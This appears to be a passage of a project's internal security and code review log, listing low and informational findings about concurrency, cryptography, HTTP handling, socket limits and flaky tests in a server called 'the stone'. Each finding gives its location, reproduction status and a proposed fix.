#### R9-FEAT-4: Two small faults of the entry code: a replacement under `keep: member` keeps the old `about`, and a feature removed and switched on again while a write waits ends as an internal error

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: FeatureManager.java :416-424, :925-947 (`replace` never sets `aboutId`); :732-739 (`stillWritable` refreshes a row which may be gone; `pruneExpired` :1063-1066 compares the ids)
- What: (a) A kind declared `keep: member` with `about`: a Member who writes about A and then about B keeps one entry with the new content which still says A, is removed with A, and whose closed check ran against B (no declaration which is shipped combines the two; see R8-FEAT-5). (b) `EntityNotFoundException` is not an EDSException, so the request ends as an unexpected failure in place of a 404; nothing is written.
- Reproduction: Not run.
- To close it: (a) set `aboutId` in `replace`, or refuse `member` with `about` in a declaration; (b) compare the id of the row found with the one read before.

#### R9-HTTP-2: `eds.stream.max.downloads` and `eds.stream.max.uploads` are not held below the pool of connections, though the code and SECURITY.md say so

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: SettingManager.java :371-373 (0 to 1000, 0 = no limit); StreamLimit (class comment); WriteLimit.take; SECURITY.md, "Places of the streams"
- What: With the limit set to 30 or to 0 by the Stone Administrator, five Members with six streams each make `running()` reach the budget (24 at a pool of 30): every write of the stone is answered 503 while the streams are held, and each stream holds a connection, so logins and reads starve too. "They hold at most 16 of the 30 connections" is true at the default only. **2026-12-13 (REVIEW_CODEX.md, transport, identity and capacity):** the review notes that `WriteLimit` (:144-155) accounts for active streams with `PoolSize.budget`, which floors the budget at one, and asks that the reserve be measured at each supported pool size (peak connections, heap, queue depth, rejected work, recovery time under mixed traffic; permits returned on cancellation). Not checked by us; the measurement belongs to the load gates.
- Reproduction: Not run.
- Step done (ticket T8, 2026-12-11): Tolk shows the hint for `EDS_DB_POOL_SIZE` and the stream limits and flags a stream limit at or above the pool budget (`watch` while the pool is only assumed, `near` once stated); the stone does not report its pool size (a 2.1 follow-up).
- To close it: Refuse a value above the budget of the pool less a reserve (and 0) in `SettingManager`, or clamp it in `Settings`.

#### R9-DATA-2: The peers channel: a deaf LISTEN connection is never noticed, a body over 2 MiB is sent though every receiver drops it, and a stone which just started takes replayed messages within the clock skew

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: The stone; relevance: Accept (proposal)
- Where: PostgresPeers.java :211-220; Peers.java :406-428 (`pieces`), :461, :468, :537 (`sent < connectedAt`)
- What: (a) On a half-open connection `getNotifications` times out for ever; the stone already hears its own `alive` every 5 s on the channel and does not use it as a heartbeat: it takes its peers for gone and misses SETTINGS, MASTERKEY and ACCESS until the socket fails. (b) The sender has no bound: a body over about 2.09 M Base64 characters goes out as hundreds of NOTIFYs which each receiver drops, the hole makes them run `gap()` (every socket client is closed), and the answer to the hello (`PRESENCE_ALL`, unbounded) can be too large again, every 5 s. (c) A new stone has no memory of sequences; a sender whose clock is ahead (up to 120 s is taken) can have its last messages replayed once by whoever can NOTIFY (every handler is checked against the database or cosmetic; `rotation-wait` holds a rotation back for an hour).
- Reproduction: Not run.
- To close it: (a) "own alive not heard for longer than the gone time" reconnects; (b) refuse or split at the sender and log; (c) an epoch or nonce of the hello in the answers.

#### R9-TEST-2: `EdsAuthLimitTest.testFailuresAtTheSameMomentAllCount` fails on a machine of 8 cores: one of 20 wrong logins at the same moment is answered 503 where 401 is expected

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: eds-quarkus/src/test/java/net/haugr/eds/quarkus/EdsAuthLimitTest.java :65 (`CONCURRENT_ATTEMPTS = 20`), :160-180
- What: Seen on 2026-12-10 in three runs (the eds-quarkus suite, the class alone, and the class alone on the tree before R9-AUTHZ-1), each time `expected: <401> but was: <503>` at :178. The test sends 20 wrong passphrases for one account at once and expects each to be counted; the places to check a passphrase (a share per source, by the number of processors) answer one of them as busy. Whether the count of failures is then right was not looked at; the test stops at the first 503. A first fix (ask a busy answer again, up to 30 times) was tried on 2026-12-10 and did **not** help: the test still met a 503 after 80 s, so the busy answer is not a passing shortage of places to check a passphrase, and its cause is not known (to look at: the wait for the lock of the account row when 20 transactions count on it at once, the lock timeout of 3 s, the write places). The fix was taken back; the test is as it was.
- Reproduction: `./mvnw -o -Dstone -pl eds-core,eds-quarkus test -Dtest=EdsAuthLimitTest` on 8 cores.
- To close it: Find which limit answers the 503 (the message of the answer and the log of the stone say it), then decide whether the test or the stone is wrong: 20 wrong logins for one account at the same moment must each be counted or be told to come again, and a login which is told to come again must get through.

#### R9-DATA-4: `eds_keys` has no unique key: a second row with the same Circle, algorithm and status is accepted without a word

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: eds-schema.sql (`eds_keys`); found when FakeEntityManager loaded data.sql twice and the three key rows became six (R9-CRYPTO-1)
- What: Nothing in the table stops a second ACTIVE row of one Circle. Since R9-CRYPTO-1 a row of that kind fails its seal or makes `begin()` answer "nothing to do" for another id, so the effect is loud or inert, but the database itself would refuse it with a partial unique index (one ACTIVE row per Circle).
- Reproduction: Insert two ACTIVE rows for one Circle by SQL: both are accepted.
- To close it: A unique index on (circle_id) where status is ACTIVE; a schema change, so before go-live (clean break).

#### R9-TEST-3: The helper `awaitBlocked` is copied into five race tests and polls `INFORMATION_SCHEMA.SESSIONS` on H2, which fails with an internal NullPointerException when a session closes meanwhile

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: AbstractRotationLockOrderTest (made robust, R9-CRYPTO-1), AbstractAuthorizationRaceTest:1208, AbstractNameRaceTest:853, AbstractFeatureRaceTest:713, AbstractWriteLimitRaceTest:1017
- What: H2 lists its sessions without a lock; a session closed meanwhile has no transaction and the view fails with `this.transaction is null`. It errored once in RotationLockOrderH2Test (rerun green). Only that class got the bounded retry; the four other copies have the same race.
- Reproduction: Not reproduced; read from the helper and the stack of the one failure.
- To close it: One shared helper with the bounded retry of that one H2 failure, used by all five.

#### R10-DATA-1: A request which runs while its own Member rotates keys fails with 500 "A cryptographic operation failed"

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: eds-core, `holdOwnAccount` (checks only that the row exists); report f3-review F3-6
- What: R8-DATA-4 covers the 401 on the passphrase check, not this case. Read in the reports; not run.
- Reproduction: Not run.
- To close it: Reproduce first (a request in flight during the Member's own rotation); answer 409 or retry, as the rotation rules say.

#### R10-HTTP-2: The answer to an aborted HTTP/2 request without a length is logged as an ERROR with a stack when it fails on the closed connection

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: FailureMapper, CommonService (only `ClientAbortException` is known for streamed content); report f1-review F1-3
- What: The truncated-body half of F1-3 does not reproduce by reading (BodyReceiver sets `over` in release()). The log noise is left. Not run.
- Reproduction: Not run.
- To close it: Treat the abort of a streamed answer like ClientAbortException, at a lower level.

#### R10-HTTP-1: Follow-ups of the socket cap and budget (R9-HTTP-5): no heartbeat for half-open connections; pongs of an authenticated connection are not counted; the frame string is built before the budget is asked; the honest page is not bounded by the inline size of an entry

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: SocketHub.java, UnsentBudget.java
- What: The cap (16 per Member) and the unsent budget are fixed. Left, and written in SECURITY.md: a half-open connection lives until the 10 s close or TCP gives up; a hog which answers pings is not charged for them; the margin of the share (64 Mi) over an honest reader is thin; cap and budget are constants, not settings.
- Reproduction: Not run.
- To close it: A heartbeat; count pongs; ask the budget before building the frame; a setting if an operator needs one.

#### R10-TEST-1: RotationLockOrderPostgresTest failed once ("The rotation did not start", AbstractRotationLockOrderTest:665) and was not reproduced; no JSON round-trip test of `nextSecret`; no restart test between take-over and retirement

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: eds-core AbstractRotationLockOrderTest; eds-api MasterKeyRequest; eds-testing
- What: One failure in a first eds-core run of S1 (the class passed alone 44/0, the suite on rerun); not run on the base, so the cause is unknown. A flaky test is a defect to be understood.
- Reproduction: Not reproduced.
- To close it: Understand the race (run on the base tree and the S1 tree, many times alone); add the two missing tests.

#### R9-HTTP-9: The forced close of R9-HTTP-4 reaches the transport by the name of a library class: if that class is renamed in a later version, `abort()` takes the plain close silently and the stone is open to R9-HTTP-4 again

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: SocketEndpoint.SessionConnection.abort (reflection on `UndertowSession.forceClose` by class name, one WARN when it is missing)
- What: The library offers no public way to end the transport of a session. The WARN is logged once; nothing fails a build when an upgrade of quarkus-http-websocket renames the class or the method. `EdsSocketAbortTest` fails on such an upgrade only when the flood test runs against the new library, which every gate does, so the gap is the time between a library upgrade and the next gate.
- Reproduction: Not run.
- To close it: Keep `EdsSocketAbortTest` in every gate (it is); on a library upgrade read the class again; an `EdsSocketAbortTest` assertion that the WARN is not in the log of the test stone.

#### R9-HTTP-10: `SocketHub` schedules its timers on a timer which can reject after the shutdown (`RejectedExecutionException`) in the paths of `drop`, `refuse` and the abort

- Severity: Low; read in the code again by the coordinator
- Scope: The stone; relevance: Fix if cheap
- Where: SocketHub.java, the `timer.schedule` calls
- What: A close which happens while the hub shuts down schedules an abort on a timer which is stopped: the exception is thrown into the close path. The connection is gone with the stone anyway, so the effect is a stack trace in the log at shutdown. Found by R4 of R9-HTTP-4; the call existed before it.
- Reproduction: Not run.
- To close it: Catch the exception at the schedule and run the abort at once.

#### R9-HTTP-6: An ACCESS message which is lost between two stones is never made up for, against SECURITY.md: the socket of a removed Trustee on the other stone keeps getting the entries of the Circle

- Severity: Low; plausible: the logic was traced, the effect not shown
- Scope: The stone; relevance: Fix if cheap
- Where: SocketHub.java :590 (`onGone` clears the presence only), :804-808; Peers.java :448-454 (messages dropped for a clock skew over 120 s), :546-549; PostgresPeers.java :108-120, :210-216 (`close()` drops what waits to be sent)
- What: SECURITY.md says "a stone which misses the message still ends the access at its next check, which reads the database". A check happens only when a version is raised, which only a message does; a miss heals only when a hole in the sender's numbers is seen. None is seen when the sending stone stops with the NOTIFY still queued, when its database connection was down for over 15 s (the others forget it and take any higher number afterwards), or when the clocks differ by more than 120 s (every message is dropped with one WARN a minute). The socket of the Member on the other stone then keeps getting ADDED and CHANGED entries (clear content for a room) and signals until the Session ends or another change touches the Circle or the Member. REST and the socket's own requests are refused; only the push leaks. **2026-12-13 (REVIEW_CODEX.md, multi-instance revocation; the review did not establish unauthorized delivery, so this row stays plausible):** asks for a stated maximum interval for enforcing a revocation across stones, and a controlled test transport for ordinary delivery, reconnect, out-of-order callbacks and reconciliation of a missed notification (the last authorized event and the first denial per peer); without it, limit the release claim to the topology verified. Not checked by us beyond reading that SocketHub reacts to an announced gap and not to a lost single message, which is this row.
- Reproduction: Not run.
- To close it: In `onGone` and when messages are dropped for the skew: raise the version of everyone and run `checkAll()`; send what waits at a stop; check joined connections from time to time.

#### R10-AUTH-2: Re-issuing an expired invitation races its acceptance: the inviter's stale save overwrites the account which was just accepted back into a pending invitation

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: ProcessMemberManager.java :296-326, :419-477 (inviteLocked); CommonDao.java :257 (saveChecked, no @Version, expired rows not held)
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (AUTH2): the stale `saveChecked` of the inviter (the row is read, then written without a lock and without a version) overwrites the just-accepted account into a pending invitation again: its keys, passphrase, salt and recovery code are destroyed and its Trustee rows are unreadable.
- Reproduction: Not run (reasoned by the reviewer); not run by us.
- Status (2026-12-13): reported by the Mistral review (AUTH2, Low, reasoned), not yet verified by us (the lines were not read for this row). Related to R9-AUTHZ-5, which found the same expired-invitation path with two inviters; this one is worse in its effect and has an invitation just accepted as the victim.
- To close it: In the expired branch of `inviteLocked` take the member row and check again after the lock (as R9-AUTHZ-5 proposes); a test with an acceptance in between. If the owner accepts R9-AUTHZ-5, this row is the reason to look again: it is a loss of an account, not of an invitation.

#### R10-CRYPTO-1: One corrupted stored value and one injected `eds_masterkey` row lock the whole stone, and a restart does not unlock it while the injected row stands

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Owner decision (the rule of corroboration)
- Where: MasterKey.java :760-799, :712-727; eds-schema.sql :170-187
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (CRYPTO1): version bytes are read before the GCM tag, so a value with a known version and a bad tag triggers the self-lock; with an injected `eds_masterkey` row (KCV mismatch) the restart keeps the lock; the repair needs SQL. A writer of the database can do this already, so it is a denial of service by a database writer, a limit R9-CRYPTO-3 is the neighbour of.
- Reproduction: The reviewer ran a proof of concept; not run by us.
- Status (2026-12-13): reported by the Mistral review (CRYPTO1, Low, proof of concept run by the reviewer), not yet verified by us. The close needs a design decision of the owner: when does the stone believe that its own MasterKey is damaged (how many values, or the row seen twice)?
- To close it: Gate the self-lock on corroboration (several values, or the row seen across two looks) and answer a per-record INTEGRITY_ERROR otherwise. The owner decides the rule.

#### R10-HTTP-4: An upload rolled back in the middle answers 4xx with the message of the root cause, against the rule that the client gets a reference and not the cause

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: UploadDataManager.java :323, :398-407
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (HTTP2): an internal exception text goes to the client as VERIFICATION_WARNING (invariant 9 of the reviewers: reference, not the cause).
- Reproduction: Read; not run.
- Status (2026-12-13): reported by the Mistral review (HTTP2, Low, reasoned), confirmed by us in the code (read): `UploadDataManager` :323 answers `VERIFICATION_WARNING` with "The upload failed and was rolled back: " plus `rootMessage(e)`, the message of the root cause, which can be a RuntimeException text.
- To close it: A fixed text and an `UnexpectedError` reference, the cause only in the log.

#### R10-BBOX-1: GET /status key guessing is the one unauthenticated secret check without a bound per source: every miss costs a SHA-512 and a database query with no delay or share

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap (or accept)
- Where: StatusBean.java :237-256; StatusManager.java :147-152
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (BLACKBOX1).
- Reproduction: Run live by the reviewer.
- Status (2026-12-13): reported by the Mistral review (BLACKBOX1, Low, run live: 600 of 600 answered at about 254 requests a second), not yet verified by us (the lines were not read for this row; no run). Guessing 256 bits is hopeless, so the effect is the load on the database only.
- To close it: A budget of misses per source, or write it as an accepted limit in SECURITY.md.

#### R10-BBOX-2: Malformed typed input (bad JSON, an unknown enum, an unparseable `since`) is answered with a bare empty 400 or 404, without the returnCode body of openapi.json

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: FailureMapper.java :58-60
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (BLACKBOX2): contradicts openapi.json and the contract of `CommonService`. Related: HTTP4-7 / BLACKBOX4-10 (accepted) and R9-HTTP-3 (b).
- Reproduction: Run live by the reviewer.
- Status (2026-12-13): reported by the Mistral review (BLACKBOX2, Low, run live), confirmed by us in the code on the cause (read): `FailureMapper.toResponse` :58-60 returns the response of a `WebApplicationException` as it is, so one without an entity has no EDS body. Not run by us.
- To close it: Wrap an entity-less WebApplicationException in an EDS JSON error in `FailureMapper`.

#### R10-TEST-2: AccountRecoveryTest.testASessionMadeAgainstTheOldSaltIsNotOpenedAfterAPassphraseChange failed once in a broad run at line 829 ("No Session could be found." where "Cannot authenticate the Account from the given Session." was expected) and passed on rerun

- Severity: Low; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap (to be understood)
- Where: eds-core/src/test/java/net/haugr/eds/core/AccountRecoveryTest.java :803-830 (the fixture :805-806, the assertion :826, :829); SessionEntity.java (findByMember order: expire, id); AbstractManager.java :398-426
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): the warning assertion at :828 passed, the message at :829 did not. The test chooses the first Session of the member separately from the token, and asserts that one row exists, which proves neither that the row is the token's nor that the old-key check was the one exercised. A flaky test is a defect to be understood, not rerun (R10-TEST-1 is the other).
- Reproduction: Not reproduced (38 of 38 passed on rerun, per the review).
- Status (2026-12-13): reported by REVIEW_CODEX.md (a test discrepancy, Medium for test assurance by its judgment), not reproduced by it (a rerun passed 38 of 38 with `-Dstone`) and not by us (read only). Not a known flake of this file. What we read: "No Session could be found." is thrown only when `findSessionByChecksum` finds no row (AbstractManager :425), while "Cannot authenticate the Account from the given Session." follows a found row which does not open (:416-419); in the test (AccountRecoveryTest :805-826) the checksum comes from `dao.findSessions(member).getFirst()`, the Session with the earliest expiry, which is not necessarily the Session of the token just made by `login(MEMBER_1)` if the member has another one, so a checksum of another Session would give exactly the message the review saw. Plausible, not shown.
- To close it: Establish the identity of the test Session before and after the simulated change (select it by the token's checksum, not by position), clear the persistence context, assert the intended internal decision with a test-only observation and that the write changed nothing, keep the outward messages generic and do not accept either message; keep the failing log when judging repeatability.

#### R9-AUTHZ-6: Small items of the account code

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: ProcessMemberManager.java :143-146, :1010-1014, :1047-1052; AbstractManager.java :413-414
- What: (a) "Not the passphrase the account was made with" compares the bytes, PBKDF2 sees the NFKC form: a passphrase which differs only in its Unicode form passes and is the same key (found by two reviewers; SECURITY.md :173). (b) INVALIDATE and the delete of the own account only refresh after the lock, where UPDATE, REKEY and RECOVER refuse when the passphrase changed meanwhile. (c) The removal of an expired Session is followed by a throw, so it is always rolled back; the hourly sweep removes the row.
- Reproduction: Not run.
- To close it: (a) compare the normalised forms; (b) `lockAndRereadMember` and refuse on false; (c) drop the line or remove in a transaction of its own.

#### R9-CRYPTO-6: Small items of the key code

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: MasterKeyRotationManager.seal :468-491, anewTrustee :527-536; MasterKey.java :554-569, :956-961; DataStreams.java :168, :256-285, :308-322; CircleRotations.offer :129
- What: (a) `seal()` catches only CryptoException: a Trustee row with `previous_circle_key` set and `previous_key_id` NULL (neither is sealed) throws a NullPointerException which stops the whole rewrap batch at the same row each run, against "one bad row doesn't keep the job from the rest" (a facet of R2-DATA-8). (b) `retire()` answers true from its first check even when the swap removed nothing. (c) `startUnauthenticatedRead` takes `last == 0` as "never", but `System.nanoTime()` may be 0 or negative. (d) The writing side of a stream never checks the count of chunks against 2^32 (256 TiB at 64 KiB; the unknown-length path has no bound). (e) A range read which ends before the last chunk does not see a cut at a chunk border (it is in the nature of the format, and not in SECURITY.md). (f) `offer()` runs the claim of the database on the thread of the request (up to 20 s), where its Javadoc says the request is not held up.
- Reproduction: Not run.
- To close it: Each is a line or a sentence.

#### R9-FEAT-5: Small items of the Circle, data and feature code

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: ProcessTrusteeManager.java :302-323; ProcessCircleManager.updateCircle :243-291; ProcessDataManager.java :268-289; FetchDataManager (root listing); FeatureManager.java :230-233, :264-267
- What: (a) `chamberVersion` reads `JsonNumber.intValue()`: 4294967298 and 2.9 are read as 2, a value a client reads otherwise can pass the compare-and-set. (b) `updateCircle` with a `circleKey` goes round the version check of `setSecrets`, so the key version can go down (E2E.md promises it only rises). (c) The comment "Even the last administrator may leave" is stale: the code and SECURITY.md refuse it. (d) DELETE does not refuse the id of a thumbnail as UPDATE, COPY, MOVE and upload do. (e) A root listing with `includeHidden` shows the folder of a feature which is OFF. (f) `enterWrite()` runs before `onlyStoneAdministrator()`, so one who is refused took a write place first.
- Reproduction: Not run.
- To close it: Each is a line.

#### R9-HTTP-3: Small items of the HTTP layer

- Severity: Info; plausible: the logic was traced, the effect not shown
- Scope: The stone; relevance: Fix if cheap
- Where: eds-quarkus/pom.xml (quarkus-rest-jackson, no `StreamReadConstraints`); the `@NotNull` request parameters of the services; ByteRange.parse; UploadDataManager.rolledBack / rootMessage; RateFloor.nanosLeft
- What: (a) A String field of a request is probably capped at Jackson's 20,000,000 characters: with `eds.data.max.inline.size` above about 15 MiB an entry content is received whole and answered with a bare 400 (not confirmed: the default of Quarkus was not read). (b) A body of `null` or no body on an RPC endpoint is probably answered by the framework's own constraint answer, which names the Java method (a facet of HTTP4-7). (c) `ByteRange` takes a sign (`bytes=+5-+9` is served; `bytes=--5` and `bytes=-0` are 416 where the comment says "ignored"). (d) A failed upload whose cause is neither SQL, EDS nor JCE answers with the text of the cause, against "Errors tell nothing of their cause". (e) The pace floor of a download has no cap on the credit earned: after 1 GB in ten seconds a client may be silent for hours but for the 60 s of a write, so it holds its place until the transaction timeout (SECURITY.md accepts the floor as a cost, not a protection).
- Reproduction: (c) and (d) read in the code; (a) and (b) not confirmed.
- To close it: (a) set the constraint to match `BodyCounter.limit`; (b) a mapper for ConstraintViolationException; (c) digits only; (d) a fixed text and a reference; (e) cap the credit.

#### R9-DATA-3: Reads and bulk statements over sealed columns which do not check a seal, and small items of the persistence code

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Accept (proposal)
- Where: MemberEntity.java :70 (`member.removeExpiredInvitations`); TrusteeEntity.java :98-117; FeatureDao.findEntriesOlderThan; ManagementBean.java :292-295; SchemaManager.java :316; StartupBean.initializeSettings; DataTypeEntity `type.findByName`; CommonDao.java :1363 (REVIEW.md R4-8); FeatureManager.refuseClosedBelow (R4-10); eds-schema.sql :220 (R4-11)
- What: (a) The sweep deletes by the sealed `invitation_expire` without loading the row: a database writer who sets the column on an account has the stone delete it (the same as a delete by hand). (b) The "last Trustee" and "last Administrator" queries use `not exists` over Trustee rows which are not verified. (c) Entries are pruned by the unsealed `added`; `next_position` is unsealed. (d) `SettingsSharing.changed()` runs for every settings request, reads too, so each read makes every peer load the settings. (e) A database migrated past this build while it waited for the schema lock is reported as "upgrade failed", not "database is newer". (f) An unverified `eds.is.ready` row is copied into memory before the MasterKey is loaded. (g) `type.findByName` uses the `lower()` of the database, the unique constraint is case-sensitive. From REVIEW.md 9.3, never rows: (h) `findMemberOfHighestPasswordCost` runs under `withoutCheck`, a later eager association in that window would load unchecked (R4-8); (i) `refuseClosedBelow` walks the subtree a second time while the Circle row is locked (R4-10); (j) `eds_members.invited_by` has no index (R4-11).
- Reproduction: Not run.
- To close it: No authority is gained by any of them; each is a note or a line.

#### R9-HTTP-7: Small items of the socket and the transport layer

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: TlsCertificateCheck.java :53-64; BodyReceiver.java :386-392; SocketHub.java :250, :314-330, :1290-1296; SanitizerSchedule
- What: (a) The certificate check reads the kind of the public key of the first PEM certificate only: not `notAfter` or `notBefore`, and not the p12 and jks stores which `SecureTransport.KEY_STORES` takes. A stone with an expired certificate starts without a word, and HSTS (a year) then keeps the browsers out (see R6-HTTP-14). (b) `Pending.release()` (`give = taken; taken = 0`) can run from the exception handler of the request and from the end handler at once and give the same bytes back twice; the pool is then counted too low until `BodyGate.give` throws in an end handler (plausible: a reset exactly as a worker ends the answer). (c) `scheduleAtFixedRate(this::closeExpired, ...)` stops for good if one run throws (no path which throws was found). (d) A connection evicted from the pre-AUTH places between its `admit` and its `clients.put` is not closed until the 5 s timer. (e) The account name of an identity is taken at AUTH: presence and signals carry the old name after a rename. (f) The sanitizer schedule has no `concurrentExecution = SKIP` (on H2 a run over an hour would overlap; R6-DATA-12).
- Reproduction: Not run.
- To close it: (a) `checkValidity()`, a warning within 30 days of the end, the same in a health check; (b) an AtomicLong and `getAndSet(0)`; (c) a try around the body; the others a line each.

#### R10-AUTH-3: Texts say "Stone Administrator" where the code means any account with the role ADMIN (status key checks and their message)

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: StatusManager.java :120-124; MemberRole.java :29-31 (correct); Permission SANITY (not read); README.md :28-32 (R9-DOC-2)
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (AUTH3): three texts say Stone Administrator where the code checks the role ADMIN; the schema of MemberRole said an ADMIN runs any Circle (read by us: it says the first administrator, which is right). REVIEW_CODEX.md found the README to be the clearest case (README :28-32 against SECURITY.md :24-31); see R9-DOC-2 and R9-AUTHZ-2.
- Reproduction: Read.
- Status (2026-12-13): reported by the Mistral review (AUTH3, Info, reasoned); partly confirmed, partly found wrong by us in the code. Confirmed: `StatusManager.administrator` :120-124 checks the role ADMIN and its message says "the Stone Administrator" (this is R9-AUTHZ-2). Found wrong: the schema text of `MemberRole` (:29-31) says that of the administrators the FIRST alone changes the settings, makes administrators and "runs any Circle", which is what the code does (ACCESS-1), so no mismatch there. The third place (Permission SANITY) was not read.
- To close it: Align the texts with SECURITY.md and ACCESS-1, with the decision of R9-AUTHZ-2.

#### R10-AUTH-4: The member list hands every member the names of the pending invitations (and, by the shape of the row, whether one was accepted)

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Owner decision
- Where: FetchMemberManager.java :105-108, :149-170
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (AUTH4): a pending invitation is a member row, and the list of members does not filter it out for a Member who is not an administrator.
- Reproduction: Not run.
- Status (2026-12-13): reported by the Mistral review (AUTH4, Info, reasoned), not yet verified by us (we read `FetchMemberManager.convert`, which hands every field of a row to the list; whether the invitation-marker rows reach a non-administrator was not traced).
- To close it: Filter the invitation-marker rows out of the list, or show them to administrators only; the owner decides whether the group should see who is invited (the small-group lens may say yes).

#### R10-CRYPTO-2: The chunk nonce casts the 64-bit chunk index to `int` while the reader accepts up to 2^32-1 chunks: above 2^31 chunks two chunks of one object would share a nonce

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: DataFormat.java :299-304, :238-253, :312; DataStreams.java :160
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (CRYPTO2): unreachable under the data limits as the reviewer found them.
- Reproduction: Not run.
- Status (2026-12-13): reported by the Mistral review (CRYPTO2, Info, reasoned), confirmed by us in the code on the one point we read: `DataFormat` :312 puts `(int) index` into the chunk nonce. The reader limit (up to 2^32-1 chunks) and the data limits (so that it is unreachable) were not checked by us.
- To close it: Refuse `chunks > 0x7FFFFFFF` in the reader (one line).

#### R10-HTTP-5: The count of refused recoveries which PLAN.md promises "in the status" is counted but never put into a sample

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: StatusCollector.java :164-177, :343-390; PLAN.md :3996
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (HTTP3).
- Reproduction: Read by the reviewer.
- Status (2026-12-13): reported by the Mistral review (HTTP3, Info, reasoned), not yet verified by us.
- To close it: Put `recoveryRefusedTotal()` into the load sample and name it in STATUS.md.

#### R10-HTTP-6: Refusals of the Vert.x layer (413, 411, 400, 503 from BodyLimit, BodyGate, PlainPath) carry no CORS headers, so a cross-origin Rune page cannot read the reason

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap
- Where: BodyLimit.java :320-341; BodyReceiver.java :331-352; PlainPath.java :83-123
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (HTTP4).
- Reproduction: Read by the reviewer.
- Status (2026-12-13): reported by the Mistral review (HTTP4, Info, reasoned), not yet verified by us. Close to R9-HTTP-3 (b) and HTTP4-7 (the answers of the body reception), which are about the contract of the answers.
- To close it: Add the CORS headers in `BodyLimit.refuse` when the Origin is allowed.

#### R10-DATA-4: When the queue of 10,000 texts of the peers channel is full, the oldest piece is dropped, which splits a message of several pieces and costs the receiver a wait of 30 s and a full resync

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Accept (proposal)
- Where: PostgresPeers.java :135-144
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (DATA3).
- Reproduction: Read by the reviewer.
- Status (2026-12-13): reported by the Mistral review (DATA3, Info, reasoned), not yet verified by us (we read only that the queue constant `MAX_WAITING` is 10,000 in PostgresPeers.java :64). The neighbour of R9-DATA-2.
- To close it: Drop whole messages (the head carries sender and number), not pieces.

#### R10-FEAT-1: MISS of 4919eeaf (R9-E2E-4 (d), criterion 23): the reserved feature names `file`, `thumbnail` and `name` are enforced only in Rune's declaration test, so any other client can declare a feature with a colliding context

- Severity: Info; traced by the reviewer
- Scope: The stone; relevance: Fix if cheap (a miss of 4919eeaf)
- Where: FeatureManager.java :230-252 (putFeature); FeatureDeclaration.java; FEATURES.md :689-691; eds-quarkus/src/main/webui/scripts/test-features.ts
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (RUNE3, a miss). Caused by: 4919eeaf (2026-12-13): it reserved the three words in the document and in a test of Rune over the declarations, but not in the stone, which is the only place all clients pass.
- Reproduction: Read.
- Status (2026-12-13): reported by the Mistral review (RUNE3, Info, reasoned), confirmed by us in the code (read): `FeatureManager.putFeature` :230-252 accepts any feature name (it only compares the name of the declaration with the path), `FeatureDeclaration` has no reserved word, and the reservation of 4919eeaf exists in FEATURES.md and in the test `scripts/test-features.ts` only. A MISS of that change (the rule "an improvement must not result in new findings"). The reviewer rated it Info because a runtime collision needs a kind shaped like a Data Object id.
- To close it: Refuse the reserved first words in `putFeature` (one check closes the class for every client), with a test; a change of the stone, so a small gate and the 15 minute load test only if the rule says so for a change of the feature path.

